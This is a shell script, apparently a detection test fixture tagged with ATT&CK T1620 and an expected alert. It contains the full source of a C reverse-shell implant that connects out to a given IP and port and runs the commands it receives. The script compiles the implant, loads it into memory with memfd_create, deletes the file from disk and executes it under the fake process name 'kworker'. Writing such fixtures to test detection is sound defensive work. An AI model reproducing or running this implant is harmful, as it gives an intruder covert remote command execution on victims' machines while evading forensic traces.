#!/bin/sh
# @file memfd-implant.sh
# @brief A small compiled program that reads commands from a socket of its own is put in an anonymous file in memory and run from there, and what was compiled is removed: no shell has the connection and no file of the program is left.
# @author Santiago Caicedo
#
# source: fileless execution with memfd_create (ATT&CK T1620), applied to an implant
# mode: reverse-tcp
# needs: cc python3
# expect: alert
# rule: X1
# severity: high

dir=$(mktemp -d) || exit 1
cat > "$dir/implant.c" <<'SOURCE'
#include <arpa/inet.h>
#include <netinet/in.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <unistd.h>

int main(int argc, char **argv)
{
	struct sockaddr_in addr = { .sin_family = AF_INET };
	char line[512], out[512];
	FILE *conn, *cmd;
	int fd;

	if (argc != 3)
		return 2;
	addr.sin_port = htons(atoi(argv[2]));
	inet_pton(AF_INET, argv[1], &addr.sin_addr);
	fd = socket(AF_INET, SOCK_STREAM, 0);
	if (fd < 0 || connect(fd, (struct sockaddr *)&addr, sizeof(addr)) != 0)
		return 1;
	conn = fdopen(fd, "r+");
	if (!conn)
		return 1;
	setvbuf(conn, NULL, _IONBF, 0);
	while (fgets(line, sizeof(line), conn) && strcmp(line, "exit\n") != 0) {
		cmd = popen(line, "r");
		if (!cmd)
			continue;
		while (fgets(out, sizeof(out), cmd))
			fputs(out, conn);
		pclose(cmd);
	}
	return 0;
}
SOURCE
cc -o "$dir/implant" "$dir/implant.c" || exit 1
exec python3 -c 'import os,sys
m=os.memfd_create("",0)
with open(sys.argv[3],"rb") as f:
    data=f.read()
while data:
    data=data[os.write(m,data):]
os.unlink(sys.argv[3])
os.execv("/proc/self/fd/%d"%m,["kworker",sys.argv[1],sys.argv[2]])' "$1" "$2" "$dir/implant"
